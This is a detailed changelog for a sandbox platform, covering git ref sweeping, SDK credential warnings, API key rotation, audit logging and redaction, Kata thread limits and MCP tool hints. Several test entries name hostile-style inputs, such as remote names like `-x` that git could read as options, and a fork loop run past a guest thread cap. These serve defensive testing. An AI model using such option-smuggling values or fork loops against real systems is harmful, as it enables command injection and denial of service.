- B132 review fix (round 116, same lane). The sweep no longer skips a remote whose name git accepts but the branch-name check refuses. A remote named `-x`, `+x`, `refs/x` or `HEAD` with the pushed url, and a symref such as `refs/remotes/-x/main`, are now deleted like any other, because the check is on the full ref under `refs/remotes/` (`_is_remote_ref` in `src/sandfort/toolbox/git_refs.py`) and the delete argument always starts with `refs/remotes/`, so git cannot read it as an option. Before, such a remote kept its planted symref through a credentialed push or pull. The config listing is now parsed as bytes, and a matching remote name or a `for-each-ref` line that is not valid UTF-8 answers 422 with field `remote_url` instead of being decoded into a different, missing ref name. The symref listing splits on newlines only, so a ref name holding U+2028 stays whole. A dangling symref, which `git for-each-ref` does not list, is still deleted when it sits at a matching remote's `refs/remotes/<y>/<branch>`, since those refs are deleted by name. `docs/security.md` says so. Tests first: `tests/test_toolbox_git_sibling_refs_b132.py` (remote names `-x`, `+x`, `refs/x`, `HEAD`, `@`, `a@b`, one with U+2028 and `x.` are swept, `-x` is no longer listed as a name that cannot have a tracking ref, the two non-UTF-8 refusals, and the argv for `-x`, `+x` and `refs/x` with `-x` dangling) and `tests/test_toolbox_git_sibling_refs_real_b132.py` (real git, a credentialed push and pull each for a remote named `-x`, `+x` and `refs/x`, the last with a dangling symref to `refs/heads/nothere`, after which the symref is gone, `other` did not move and `nothere` was not created).
- B74 (SDK halves, not breaking). Python `Git.clone`, `push` and `pull`, sync and async (`sdk/python/src/sandfort_sdk/git.py`), take the keyword `allow_insecure_http: bool = False`, sent as `allow_insecure_http` in the body only when true. The new `sdk/python/src/sandfort_sdk/insecure_git_url.py` defines `InsecureGitUrlWarning` (a `UserWarning`, exported from `sandfort_sdk`). A call that carries a credential and an `http://` url (`url` for clone, `remote_url` for push and pull) to a host that is not loopback emits it once, naming the host only and never the userinfo or the token, and the call still runs. It reuses `insecure_url.insecure_host`, so loopback is `localhost`, 127.0.0.0/8 and `::1`. The TypeScript SDK (`sdk/typescript/src/git.ts`) takes `allowInsecureHttp` on clone, push and pull, and the new `sdk/typescript/src/insecure-git-url.ts` emits the process warning `InsecureGitUrlWarning` with code `SANDFORT_INSECURE_GIT_URL`. `INSECURE_GIT_URL_WARNING` is exported from `index.ts`. No package version is bumped. The server side is the logged warning that already exists, and the refusal comes in a later release.
- B87 (SDK halves, additive). `GitCredential` gains the optional `allowed_host` (Python, a third field) and `allowedHost` (TypeScript). It is `host` or `host:port`, lowercased before it is sent, with no userinfo, scheme or path and a port from 1 to 65535. A bad value raises `ValueError` (Python, at construction) or `ValidationError` (TypeScript, at the call) before any request. It is sent as `credential.allowed_host` only when set. The server enforces it in a later lane, so an older server may answer 422 on the unknown key.
- B82 (additive). New `sdk/python/src/sandfort_sdk/scopes.py` with `Scope`, a `Literal` of the twelve server scopes, and `ALL_SCOPES`, both exported from `sandfort_sdk`. New `sdk/typescript/src/scopes.ts` with `SCOPES` (`as const`) and `type Scope`, exported from `index.ts`. The calls that take scopes still accept plain strings. `tests/test_sdk_scope_parity_b82.py` keeps the Python list equal to `sandfort.domain.org.Scope`, the CLI `KNOWN_SCOPES` and the TypeScript array.
- B97b-2 (SDK texts, not breaking). The pull docstring in `sdk/python/src/sandfort_sdk/git.py` and the `GitSyncOptions` comments in `sdk/typescript/src/git.ts` describe the two-step credentialed pull of B97b-1: the fetch runs under the helper, the merge or rebase runs after the helper is removed (`branch.<current>.rebase` before `pull.rebase`, then `pull.ff`), a diverged history gives 409 with `exit_code` 128, and filters and the Git LFS smudge run without the credential. Both SDK READMEs get a paragraph on it, on `allowed_host` and on the insecure url warning, and note the scope lists. Python README gets a new "Git credentials" section.
- Tests first for B74, B87 and B82: `tests/test_sdk_git_credential_b74_b87.py` (sync and async: the warning once per call with the call still sent and no flag key, the flag sent and quiet, https and loopback quiet, no credential quiet, `allowed_host` lowercased and sent, malformed values refused with no request), `tests/test_sdk_scope_parity_b82.py` and `sdk/typescript/tests/git-b74-b87.test.ts`. `sdk/typescript/tests/scaffold.test.ts` lists the two new runtime exports.
- Review fixes for B74 and B87 SDK halves (not breaking for a valid value). The `allowed_host` shape check in both SDKs (`sdk/python/src/sandfort_sdk/git.py`, `sdk/typescript/src/git.ts`) used a host pattern with an optional dot inside a repeated group, so a malformed value with a long label, such as a host followed by a path, could take seconds to minutes to refuse and blocked the Python process or the Node event loop while it did. The pattern now needs a dot between labels, a label is at most 63 characters, and a value longer than 255 characters is refused before matching. Valid values (`git.example.com`, `host:8443`, `[::1]:8443`, `example.com.`) are accepted as before, and a refused value is still refused with `ValueError` or `ValidationError` before any request. Python `allow_insecure_http` now accepts only a real `bool`, any other value (for example the string `"false"`) raises `TypeError` before a request, because a truthy string used to silence the warning and send `allow_insecure_http: true`. Both READMEs now say that a server older than the release that adds `credential.allowed_host` answers 422 to a request that carries it. Tests first: timing and length cases in `tests/test_sdk_git_credential_b74_b87.py` and `sdk/typescript/tests/git-b74-b87.test.ts`, and the non-bool refusal cases in the Python test.
- B85 (additive, no server or spec change). Key rotation is now one call. Python `Client.rotate_api_key(old_id, *, name=None, expires_in=None, no_expiry=False)` and `AsyncClient.rotate_api_key` (`ApiKeys.rotate` in `sdk/python/src/sandfort_sdk/api_keys.py`), TypeScript `client.apiKeys.rotate(oldId, { name, expiresInMs, noExpiry })` (`sdk/typescript/src/api-keys.ts`), and `sandfort key rotate <id> [--name <name>] [--expires-in-days N | --no-expiry]` (`cli/src/sandfort_cli/key_rotate_cmd.py`, registered from `keys.py`). The steps are `GET /v1/auth/whoami`, `GET /v1/api-keys`, `POST /v1/api-keys` and `DELETE /v1/api-keys/{id}` without cascade. The new key copies the scopes, sandbox labels, `max_sandboxes` and shared volume labels of the old key and keeps its name unless a name is given. It expires after the given time (`expires_in`, `expiresInMs`, `--expires-in-days`), never with `no_expiry` (`noExpiry`, `--no-expiry`), and otherwise after the lifetime the old key had (`expires_at` minus `created_at`), so a key that never expired gets a replacement that never expires. The plaintext of the new key is shown once, on stdout in the CLI. Nothing is written when the caller's own key is the old key (Python `ValueError`, TypeScript `ValidationError`, CLI exit 1 with one error line), when the old key is not in the key list (`NotFound`) or when it is already revoked or expired, or when it is a platform-admin key (Python `ValueError`, TypeScript `ValidationError`, CLI exit 1). There is no `GET /v1/api-keys/{id}` route, so the old key is read from the list.
- B85 (failure case and warning). If the revoke fails after the mint, the SDKs raise `KeyRotationError` (`sandfort_sdk.api_keys`, and `api-keys.ts` in the TypeScript SDK). Its message names the new key id and the old key id and never carries the plaintext. `new_key` (`newKey`) holds the new key with its plaintext, so it is not lost. The CLI then prints the new secret on stdout, prints the error line and exits 1, and with `--json` the one error document carries `new_key`. A revoke without cascade that leaves live keys minted by the revoked key now warns in the SDKs: Python `DependantKeysWarning` (a `UserWarning` subclass with the ids in `dependants`) from `revoke_api_key` and `rotate_api_key`, TypeScript `process.emitWarning` with type `DependantKeysWarning`. The `sandfort key revoke` command keeps its own hint and does not print the Python warning. `sandfort key rotate` prints the dependants as a `note:` line plus the `sandfort key revoke` command that ends them. A script that runs Python with `-W error` and revokes a key that has live dependants will now see the warning as an error from `revoke_api_key`. Migration: pass `cascade=True` or filter `DependantKeysWarning`. `rotate_api_key` is not affected in the same way: it re-emits the warning only after the new key is safe, and a warning turned into an error then raises `KeyRotationError` with `new_key` attached.
- B85 (TypeScript SDK, additive). `ApiKeyInfo` gains `sharedVolumeLabels` (null when the key has none) and `createApiKey` options gain `sharedVolumeLabels`, so a rotated key keeps its shared volume access. `KeyRotationError` and `RotateApiKeyOptions` are exported from `src/api-keys.ts` only and are not yet re-exported from `src/index.ts`.
- Tests first for B85: `tests/test_sdk_key_rotate_b85.py` (request order, copied fields, own-key refusal, failed revoke, warnings, sync and async), `tests/test_cli_key_rotate_b85.py` and the rotate cases in `sdk/typescript/tests/api-keys.test.ts`. `docs/connect-guide.md` gets a "Rotate with one command" paragraph in "Rotating a key" and keeps the sentences pinned by `tests/test_client_docs_r110.py`.
- B85 (review fixes). `rotate` no longer loses the new secret on three paths. First, the dependants warning is emitted after the revoke succeeded, so `-W error` or a `filterwarnings = error` setting raises `KeyRotationError` with `new_key` instead of dropping the plaintext. Second, an unexpected error during the revoke (not an SDK error) becomes a `KeyRotationError` that says the outcome of the revoke is unknown, and a cancellation or interrupt (for example `asyncio.wait_for` around `AsyncClient.rotate_api_key`) keeps its type and gains `new_key`, `new_key_id` and `old_key_id` attributes and a note that names both ids and never the secret. Third, the TypeScript SDK wraps any revoke failure in `KeyRotationError`. The warning now points at the caller's line, and an `expires_in` too large for a date raises `ValueError` before any request.
- B85 (review fixes, refusals). `rotate` refuses a platform-admin key before any write (the API cannot mint one, so the old key would be replaced by an ordinary key or, for a caller that is not a platform admin, a second live key would be left behind). It also refuses an expired key, and a replacement for a key that expires now expires after the same lifetime unless `no_expiry=True` (`noExpiry`, `--no-expiry`) is given. `expires_in` with `no_expiry` is refused. Migration: none, because `rotate` is new in this round. To rotate a platform-admin key use `create-key --platform-admin` and `revoke-key` on the host.
- Added, B1 (exec command text in the audit row, opt-in per organization, off by default, additive, lane W2-M8). New `SANDFORT_EXEC_TRANSCRIPT_ORG_IDS`, a comma-separated list of org ids that the operator sets, empty by default. It is parsed in the new `src/sandfort/exec_transcript.py` into `Settings.exec_transcript_org_ids`. Each entry must be letters, digits and `_`, at most 30 characters, spaces around an entry and empty entries are ignored, and a bad entry stops the server at start with a `ValueError` that names the variable and the entry's position, never the value. For a listed organization the `toolbox.process.execute` and `toolbox.process.code_run` audit rows, written before the driver runs, also carry `command_text`, `command_truncated` and `command_redacted` (the new `src/sandfort/services/exec_transcript_audit.py`). `command_text` is the `command`, the `argv` joined with `shlex.join`, or the `code` of a code run, redacted with `services.issue_text.redact` first and then cut to 512 characters (`MAX_COMMAND_CHARS`), so a secret that crosses the cut is still matched whole. For a listed organization the digest under `command`, `args` or `code` is taken over the stored text (see the review entry below). The digest of `stdin` stays, and the row of an organization that is not listed is unchanged. There is no API switch, and an organization cannot see or change the setting. The exit code is not recorded, because the row is written before the command runs. A completion row is a separate item. The redaction is a list of patterns, so a secret in another form (a plain `-pSECRET` argument, a header other than `Authorization`, an `export NAME=...` not starting with `SANDFORT_`) is stored as sent. `docs/governance.md` gets the section "Exec command text (opt-in per organization)" with what is stored, the patterns and their limits, and `docs/beta-terms.md` section 4 says the setting is off by default and turned on for an organisation only on its request. Nothing changes on a deployment that does not set the variable.
- Tests first for B1: `tests/test_exec_transcript_settings_b1.py` (unset and empty give an empty set, `org_a,org_b` gives both, a space, a semicolon, a 31 character entry and a non-ASCII letter are refused with the variable named and the value absent, `config.py` stays at 990 lines or fewer) and `tests/test_exec_transcript_b1.py` (a listed org's execute row redacts `Authorization: Bearer abc123` next to the command digest, a 600 character command and a 600 character code are stored as 512 characters with `command_truncated` true, exactly 512 characters is not cut, a key across the cut is redacted, `argv` is joined then redacted, code-run is covered the same way, an unlisted org's rows equal the earlier details exactly, `stdin` stays digested in both cases, and the driver still receives the command unchanged). Seven manual mutants (cut before redact, `>=` for `>`, no redaction, opt-in ignored, a space admitted in an org id, `argv` dropped, the value echoed in the error) were each killed.
- B1 review fixes (lane W2-M8, not yet released, so nothing to migrate). The digest of what ran no longer sits next to the command text. Before this fix a listed organization's row kept the unsalted `redacted-sha256:` digest and byte length of the full `command`, `argv` or `code` beside the text with only the secret replaced, so any reader of the row (an `audit:read` key, an export) could put a guessed password back for the marker, hash it and compare, and the length gave the secret's length. Now `with_command_text` puts the stored text under `command`, `args` (the `argv` of an execute) or `code`, so the recorder digests the stored text, and the row gains `command_redacted` (true when a marker was put in). This departs from the plan item that the digests stay for every organization. The rows of unlisted organizations and the `stdin` digest are unchanged. The redaction is now bounded: only the first 8,704 characters (the stored 512 plus `REDACT_LOOKAHEAD_CHARS` 8,192) are redacted, and an `argv` is quoted item by item only until that window is full, because a 16 MiB body redacted in full stalled the api event loop for one to two seconds. `command_truncated` is true when the command is longer than the window or the redacted text is longer than 512 characters. When the window ends inside a URL authority, everything after `://` is replaced, so a userinfo longer than the lookahead does not leave its start. `docs/governance.md` says all of this. Tests first: `tests/test_exec_transcript_window_b1.py` (new, `redact` never sees more than the window for a 16 MiB command or a 2.6 million item `argv`, both finish within 0.25 s, a key across the cut, a private-key block and a long userinfo past the window are redacted, a short URL keeps its host) and new cases in `tests/test_exec_transcript_b1.py` (a `Basic` credential and a userinfo password cannot be confirmed by hashing a guess against the stored digest, an unlisted row keeps the digest of what ran).
- Added, B134 (additive, not breaking). The admin command `python -m sandfort.admin_cli audit-heads` prints one signed head line per org in exactly the format `audit-export` writes as its trailer (it reuses `export_trailer` and `sign_head`, so the line binds `row_count`, `first_row_id` and `export_sha256` and carries the Ed25519 signature when `SANDFORT_AUDIT_SIGNING_KEY` is set). With `--append FILE` it adds the lines to FILE instead. An org whose newest head in FILE names the same row and hash is not appended again (`signed_at` is not compared), the file is created with mode 600, a symbolic link at that path is refused, and a file with a line that is not JSON exits 1 and stays unchanged. An org with no row, or whose newest row holds no hash (written before the chain existed), has no head. Without `SANDFORT_AUDIT_CHAIN_KEY` it prints one `error:` line and exits 2. It only reads the database and writes that file. It opens no connection except to the database it reads, and it never sends the heads to a network service. A run reads every row of every org once, because each head binds the whole chain. The point is to keep the heads where the database writer cannot rewrite them: `audit-verify --head FILE` then detects truncation and replacement of rows after the anchor (`src/sandfort/admin_audit_heads.py`, registered in `src/sandfort/admin_cli.py`). Migration: none, new command only.
- B134 docs and deploy example. `docs/audit-for-reviewers.md` gains the design note "Keeping the head outside the database" (object storage with write-once retention, a second database, a transparency log, and what `audit-verify --head` proves and does not prove against an earlier anchor). `docs/operations.md` gains the procedure "Keeping the head off the database host: `audit-heads`" with a host cron example. New `deploy/k8s/audit-heads-cronjob.yaml` is an example CronJob on the image of `deploy/k8s/api.yaml` (`worker.yaml` is an intentionally empty file with no image), non-root, with resource limits and an operator-chosen volume claim. It is not listed in `kustomization.yaml`.
- Tests first: `tests/test_admin_audit_heads_b134.py` (two orgs give two head lines that `audit-verify --head` accepts, signed heads verify with `--public-key`, a second `--append` without new rows leaves one line per org, a new row adds a head for that org only, mode 0600, deleted rows plus a new chain fail the anchor with exit 3 and `head_missing`, a symbolic link and a non-head file exit 1, no chain key exits 2 with one `error:` line, the module imports no network library, the CronJob parses with `runAsNonRoot` and limits on the image of `api.yaml`, and the docs name the command).
- B134 review follow-up (additive, not breaking, no client-visible API change). `audit-heads --append` now reads FILE one line at a time and keeps only the newest head of each org, so memory no longer grows with the file (a line over 1 MiB is refused with exit 1). It opens FILE without blocking and refuses a symbolic link, a pipe or other special file and a file with more than one hard link with exit 1, and sets a file it owns that is open to group or others to mode 600 (another user's loose file is refused). `audit-verify --head` indexes the heads of an org by the row they name, so a row is compared only with the heads that name it and the cost no longer grows with rows times heads. `docs/operations.md` now says that the compose cron example needs `POSTGRES_PASSWORD` and `DOCKER_GID` in `deploy/.env`, that `run api` mounts the Docker socket, that the cron line takes `flock -n` so runs do not overlap, and that FILE should be rotated. The claim that the command opens no network connection was wrong for a Postgres database, so the docs and the help text now say that it opens no connection except to the database it reads, and never sends the heads to a network service. Migration: none.
- Tests first: `tests/test_admin_audit_heads_b134_review.py` (a file without a final newline stays parseable and verifiable, the newest head of an org is the one compared, a changed hash on the same row appends a head, a large file is read in bounded memory, a line over the cap, a line that is not JSON names its number, a FIFO, a hard link and a loose mode, `audit-verify --head` calls a watcher only for the row its head names, the cron line and the compose variables, and the docs wording).
- Internal (B47, CLI output split, no behaviour change, nothing for a client to migrate). `cli/src/sandfort_cli/output.py` was 1341 lines and is now 830. The grapheme cluster block (`ZWJ`, the Hangul, Indic, emoji and extend range tables, `_break_class`, `_joins`, `_next_state`, `grapheme_clusters` and `cut_at_cluster`) moved byte for byte to the new `cli/src/sandfort_cli/output_cells.py` (192 lines). The relayed-text and error line helpers moved byte for byte to the new `cli/src/sandfort_cli/output_errors.py` (397 lines): `CliError`, `_free_key`, `relay_mapping`, `relay_value`, `validation_summary`, `describe_details`, `details_text`, `clean_hint`, `clean_repr_literals`, `strip_dangerous_terminal`, `api_error_text`, `describe_error`, `with_error_code` and their private helpers and constants. `output.py` re-exports every moved name, so each `from sandfort_cli.output import ...` keeps working and the moved objects are the same objects. It also keeps handing out `InvalidResponseError`, `Container`, `request_id_tail` and `plain_error_names`, which it imported itself before the split. Only the plain `ast` module and the `NamedTuple` typing import are no longer attributes of `output`, and no code in the repository took them from there. `truncate_cell`, `print_table`, `_console`, `writes_to_terminal`, `PIPED_TABLE_WIDTH`, `print_json`, `error_payload`, `never_sent`, `cli_errors` and `set_json_errors` stay in `output.py`, so the two test patches of `output.writes_to_terminal` and `output.PIPED_TABLE_WIDTH` still reach the code that reads them. Tests first: `tests/test_cli_output_split_b47.py` (every earlier name still resolves, each moved name is the new module's object, no new module imports `output`, the line ceilings, and both patches still change `print_table`).
- Ops, B14 98c (new script, not applied anywhere, no behaviour change on any deployment). New `deploy/kata-guest-limits.sh` adds or replaces `sysctl.kernel.threads-max=N` in the `kernel_params` line of a Kata `configuration.toml`, so a microvm guest kernel can refuse fork and clone with `EAGAIN` once it holds N threads, root included. Options: `--config PATH` (default `/etc/kata-containers/configuration.toml`, the `KATA_CONFIG` default of `deploy/node-setup.sh`), `--threads-max N` (512 to 4194304, default 4096, no leading zero) and `--apply`. It is a dry run by default and prints the diff. `--apply` copies the file to `PATH.bak` first (`PATH.bak.1` and so on when a copy exists), writes through a temp file and a rename, and keeps the file mode. An existing entry is replaced in place, repeats are dropped and every other entry and the rest of the file stay as they are. A second `--apply` changes nothing. A symlink at `PATH` (which `node-setup.sh` creates) is replaced by a regular file and the packaged file is left alone. `node-setup.sh` keeps that regular file across Kata upgrades instead of relinking it, so after an upgrade the operator restores the link from the `.bak` copy and runs the script again, and the script prints that note. The script exits 1 for a missing file, for no active `kernel_params` line, for more than one, for a value that is not a plain double-quoted string, and for `--apply` under `/etc` without root. It exits 2 for a bad option or value. It restarts nothing and prints the commands to run next. It has to be run with sudo on the node by the operator, and it has not been run on the hosted beta, so `microvm` still has no guest process cap (measured 2026-11-26, `docs/isolation-tiers.md`). Whether the guest init applies a `sysctl.*` kernel parameter is not measured.
- Tests first for B14 98c: `tests/test_kata_guest_limits_b14.py` runs the script on temporary copies of a sample `configuration.toml` (dry run leaves the bytes identical, `--apply` sets the entry once and a second `--apply` changes nothing, a different value is replaced and other entries are kept, the `.bak` copy equals the original, bad `--threads-max` values exit non-zero with the file unchanged, no root under `/etc`, files the script cannot edit safely, a symlinked config, and no restart tool is called). It also checks the new docs sentences. The new `tests/test_docker_kata_threads_max_b14.py` holds the docker-marked case T5, `test_microvm_tier_kata_threads_max_stops_the_fork_loop_with_eagain_and_the_vm_survives`: on a `kata` runtime it reads the guest `kernel.threads-max`, then runs a fork loop past the cap at 2 GiB and asserts `EAGAIN` and a running VM. It skips on every host without `kata`, so CI is unaffected, and its own logic is checked against a fake daemon in `tests/test_kata_threads_max_case_b14.py`. `docs/isolation-tiers.md` names the script in the process limits section and says it is not applied on the hosted beta.
- Review fixes for B14 98c (same script, still not applied anywhere). (1) T5 moved out of `tests/test_docker_process_cap_tiers_b14.py`, which is back to its 397 lines, into `tests/test_docker_kata_threads_max_b14.py`, and the fake-daemon tests moved to `tests/test_kata_threads_max_case_b14.py`. (2) The script now treats `sysctl/kernel/threads-max` and mixed spellings such as `sysctl.kernel/threads-max` as the same entry as `sysctl.kernel.threads-max`, because the guest kernel accepts all of them and lets the last win. Before, an entry after ours in another spelling left the script saying "already set" while the guest took the other value. The first such entry is replaced and the rest are dropped. (3) T5 no longer skips when the script was declared applied: with `SANDFORT_KATA_THREADS_MAX` set, a guest that reads another value fails with "kernel_params entry not applied by the guest", and without the variable the case skips as before. (4) With `--apply` the edited file is built next to the config with its mode and is the file renamed into place, so `TMPDIR` is not used and the diff shown is the content written. A dry run still uses `TMPDIR`. (5) A second docker-marked case, `test_microvm_tier_kata_threads_max_at_the_default_512_mib_records_the_outcome`, runs the loop at 512 MiB and records what stopped it without asserting survival, and the docs say a T5 pass covers 2 GiB only. (6) The script and the docs say that `node-setup.sh` keeps a regular file at the config path across Kata upgrades. Tests first: `tests/test_kata_guest_limits_spelling_b14.py`. Migration: none.
- MCP: tool annotations and package metadata (G18-6 part and G18-1 MCP part, additive, ships with the next `sandfort-mcp` release, no version bump now). All 17 tools in `mcp_server/sandfort_mcp_sandboxes.py`, `sandfort_mcp_files.py` and `sandfort_mcp_run.py` now carry a `title` and `annotations` (`ToolAnnotations`, the three shared values live in `mcp_server/sandfort_mcp_core.py`). Read-only (`readOnlyHint` true): `list_sandboxes`, `list_directory`, `stat_path`, `download_text_file`, `download_binary_file` and `get_sandbox_briefing`. Destructive (`destructiveHint` true): `delete_sandbox`, `delete_path`, `run_code`, `run_command`, `upload_text_file` and `upload_binary_file`. Not destructive (`destructiveHint` false): `create_sandbox`, `start_sandbox`, `stop_sandbox`, `make_directory` and `create_snapshot`. No tool sets an idempotent or open-world hint. The hints describe a tool to the host and enforce nothing, the scopes of the API key still decide what a call may do. `mcp_server/pyproject.toml` gains `keywords`, `classifiers` and the `Documentation`, `Issues` and `Privacy` urls, and `mcp_server/README.md` gains three example prompts, a tool hints section and a privacy section. The version in `mcp_server/pyproject.toml` and `server.json` stays 0.1.2 so the pending registry publish of 0.1.2 stays valid, the release flow bumps both.
- MCP: privacy page and plugin files (G18-1 MCP part, new files only, nothing published). `site/privacy.html` (also in `site/sitemap.xml`) states that the `sandfort-mcp` process keeps no data of its own, contains no telemetry code and sends requests only to `SANDFORT_BASE_URL`, and it repeats the limits of the hosted beta in the same text (invite-only, no SLA, not for production secrets or sensitive data). `integrations/skills/sandfort-sandbox/.claude-plugin/plugin.json` and `integrations/skills/sandfort-sandbox/.mcp.json` describe a Claude Code plugin that starts `uvx sandfort-mcp==0.1.2` with the server url and the API key taken from `userConfig`, the key marked `sensitive`. A test keeps the pin equal to the `mcp_server/pyproject.toml` version.
- Tests first: `tests/test_mcp_annotations_g18.py` (17 tools each with a title, the three sets equal the literal sets above and cover every tool, no idempotent or open-world hint, the versions stay 0.1.2, the `pyproject` urls, keywords and classifiers, the three example prompts, the plugin files parse with the pin equal to the version and the key sensitive, and the privacy page with its sitemap entry and limits).
- MCP privacy page and README, review fixes (text only, no behaviour change). `site/privacy.html` now has a section "This website" that says the pages on sandfort.dev load a script from `umami.sandfort.dev` (self-hosted Umami, no cookies) and that the `sandfort-mcp` server and the plugin files do not, so the page no longer runs analytics without saying so. The page title, description and heading now name both the MCP server and the website. The phrase "personal data section of the beta terms" links to `https://docs.sandfort.dev/beta-terms#10-personal-data`. In `mcp_server/README.md` the delete example now says that `delete_sandbox` is marked destructive so a host can ask for a confirmation, instead of promising that the host asks, and the sentence that the annotations ship with the next release is dropped from the README (it stays in this changelog). Tests: `tests/test_mcp_annotations_g18.py` (the analytics disclosure, the separate site section, the beta terms link and its anchor, the README wording).
- Docs (internal): positioning facts (G9, G10, internal strategy files only, nothing shipped, no code change). `context/positioning.md` section 5 now leads with the per-org audit chain that `audit-verify` checks (exit 3), governance in one package and one transaction, and both on one Docker host, with the `SANDFORT_AUDIT_CHAIN_KEY` caveat in the same item. Self-hosted delivery, running without KVM for the `container` and `gvisor` tiers and closeness to the Daytona SDK are kept as descriptions, not differentiators, with the primary sources read on 2026-12-02. Section 8 puts the verifiable governance stub first and widens "Iskreno o granicama". Every section 7 limit is unchanged. Section 6 replaces the stale Docker Sandboxes audit sentence with what the Docker AI Governance audit pages say (policy decisions and session events for local sandboxes only, metadata only, local `.jsonl` files or Docker Cloud for 90 days, no hash, previous hash or signature field in the record reference), and adds gVisor and Agent Substrate as CNCF Sandbox projects accepted on 2026-09-28 (CNCF landscape file). `context/brand-voice.md` section 4.3 says a challenger point compares how the chain is verified, not whether a competitor has an audit log. `context/icp-personas.md` follows section 5.
- Docs (internal): positioning facts review fixes (G9). The first section 8 stub no longer says every mutating action of the agent stays in the chain. It says every mutating API call writes an audit row, with the exceptions that `docs/governance.md` §Audit names (the PTY WebSocket attach, a member update that changes nothing and a repeat revoke), and cites that file. Section 5 item 1 and the stub say the head is signed only when both `SANDFORT_AUDIT_SIGNING_KEY` and `SANDFORT_AUDIT_CHAIN_KEY` are set (`SIGNING_WITHOUT_CHAIN_KEY` in `src/sandfort/config.py`). The sentence that other projects keep audit records now carries each check date (Docker Sandboxes 2026-12-02, BoxLite 2026-11-26, OpenShell 2026-11-24), since only Docker Sandboxes was read again.
- Ops, B23 (opt-in, default unchanged). `deploy/egress-conn-cap.sh` reads two more environment variables, both off by default and validated like `SF_SANDBOX_CONN_LIMIT` (a whole number from 1 to 100000, `0` or empty means off, `0x10`, `-1` and `100001` stop the script before any rule is written, with the variable name in the error). `SF_BUILD_CONN_LIMIT` adds one connlimit rule per IP family for image builds on the default bridge (`docker0`): IPv4 in `SANDFORT-EGRESS-BUILD`, IPv6 in `SANDFORT-EGRESS` with `-i` of the default bridge, because that bridge jumps into the shared IPv6 chain. `SF_ALLOWLIST_CONN_LIMIT` adds rules for allowlist sandboxes on `sf-br1`: IPv4 in `SANDFORT-HOST-GUARD-PROXY` (INPUT, where flows to a proxy and the DNS sink on the host land) and in `SANDFORT-EGRESS-PROXY` (FORWARD, for a proxy at another address, a flow takes one path or the other so it is counted once), IPv6 in `SANDFORT-EGRESS-PROXY`. Each rule follows the ESTABLISHED,RELATED return and sends to `SANDFORT-CONNCAP`. The chains are declared in the restore ruleset, which empties and refills them, so a second run leaves each rule and each jump once. With both variables unset the dry-run output of `deploy/host-setup.sh` is byte-identical to the one before this change (checked for the default run, a run with `SF_DEFAULT_BRIDGE_IFACE=docker0` and a run with `SF_SANDBOX_CONN_LIMIT=0`). The kernel probe now runs when any of the three caps is on. `deploy/host-setup.sh` grew by 3 lines (745). A build cap can break pip-heavy builds, because one build container opens many connections from one address. `docs/operations.md` says so next to the new item. Nothing was applied to the beta VM. Tests first: `tests/test_egress_conn_cap_bridges_b23.py`.
- Ops, B39 (warning only, decision: warn, do not refuse). New `deploy/check-forwarded-ips.sh [--strict] ENV_FILE` reads `SANDFORT_FORWARDED_ALLOW_IPS` from an env file (last assignment wins, quotes and a trailing comment removed) and prints it. A value that trusts every peer (the whole value is exactly `*`, or an item is a zero-prefix range such as `0.0.0.0/0` or `::/0`, which is what uvicorn 0.54 does) prints `WARNING: SANDFORT_FORWARDED_ALLOW_IPS is *; set it to 10.0.2.2 (see docs/operations.md, Behind a TLS-terminating proxy)` and exits 0. The plan named a pointer to `.context/deployment.md`, but the public export gate refuses a script that references the private `.context/` folder, so the pointer is the public operations guide. With `--strict` the same case exits 2. A `*` inside a list is not a wildcard for uvicorn, so it gets its own `WARNING` line and exits 0 in both modes. A missing variable prints `not set` and exits 0, because the api default is `127.0.0.1`. An unreadable file or an unknown option exits 1. `deploy/redeploy-beta.sh` runs it on the VM in the api step (warning only, the deploy goes on) and its dry run names the call. `docs/operations.md` gets one paragraph. Nothing was changed on the VM and the setting itself is still the owner's step. Tests first: `tests/test_check_forwarded_ips_b39.py`.
- Ops, G17 and B136 (docs only, nothing applied live). `deploy/umami/README.md` adds the `X-Robots-Tag: noindex` header to the Caddy, nginx and ingress-nginx snippets, with the ingress header set through the `custom-headers` annotation and a ConfigMap, not a snippet annotation (a note says not to turn on `allow-snippet-annotations` cluster-wide for it), and a check line `curl -sI https://umami.sandfort.dev | grep -i x-robots-tag`. `deploy/umami/compose.yml` gets a comment only.
- Ops, B12. `.gitignore` gets the five lines the audit demo data pack asks for: `media/video/audit-demo/footage/` and the `**/*.mp4`, `**/*.mov`, `**/*.webm` and `**/work/` patterns under `media/video/audit-demo/`. Renders and footage under that folder were not ignored before.
- Docs (B19, lane W1-L15). New `docs/sandbox-review-checklist.md`, published as `sandbox-review-checklist.html`, answers the seven groups of the criteria list in the public review "Sandboxing AI Coding Agents" (Kudelski Security, published 2026-11-23, https://kudelskisecurity.com/research/sandboxing-coding-agents, fetched as raw page text on 2026-12-02): general, filesystem access, network, secrets, system (process restrictions), dynamic changes and visibility, and coding agent support and usability. Each answer names a repository path, and each group ends with a "Where Sandfort falls short" line. The losses are stated first: secrets are handed to the sandbox, method and path rules exist only on TLS-terminated hosts and every released proxy refuses those hosts, there are no agent profiles, there is no rollback of a running sandbox's file system, process caps differ per tier with no guest cap on `microvm`, and the version is `0.1.0`. The page has no competitor columns and no mark for Sandfort. `docs/security.md` and `docs/audit-for-reviewers.md` each link it with one line. `scripts/build_docs_site.py` lists it in `MARKDOWN_PAGES`, `scripts/docs_theme.py` adds it to the footer links, and `deploy/redeploy-beta.sh` adds its key to the docs ConfigMap list, which `tests/test_docs_site_build.py` ties to the built files. `site/` is not regenerated in this lane. Tests first: `tests/test_sandbox_review_checklist_b19.py` (seven group headings, every backticked repository path exists, both neighbouring docs link the page, the builder lists it, no mark or competitor name in a table header, the losses and the source URL and date are present, plain punctuation).
- Docs (B19, lane W1-L15, review fixes). `docs/sandbox-review-checklist.md` and `docs/security.md` no longer say that `prod` relies only on the egress acknowledgement. They now describe the startup egress probe, which tests the host rules in `prod` and refuses to start when a target is reachable, with `SANDFORT_EGRESS_ACKNOWLEDGED` as an override of that refusal. The system row lists the refusals that `src/sandfort/api/app.py` and `src/sandfort/preflight.py` make. The SSH row states that credentialed git calls accept `http://` urls to a host that is not loopback and only log them, and the Secrets losses line says the token can travel in clear text there. The block_all row cites `src/sandfort/drivers/docker/hardening.py` and `src/sandfort/domain/sandbox.py`. The GitHub stars row was dropped and every remaining row names an existing path. Tests: `tests/test_sandbox_review_checklist_b19.py` now checks the losses-first block alone, the Where cell of every row, and the corrected rows. No behaviour change.
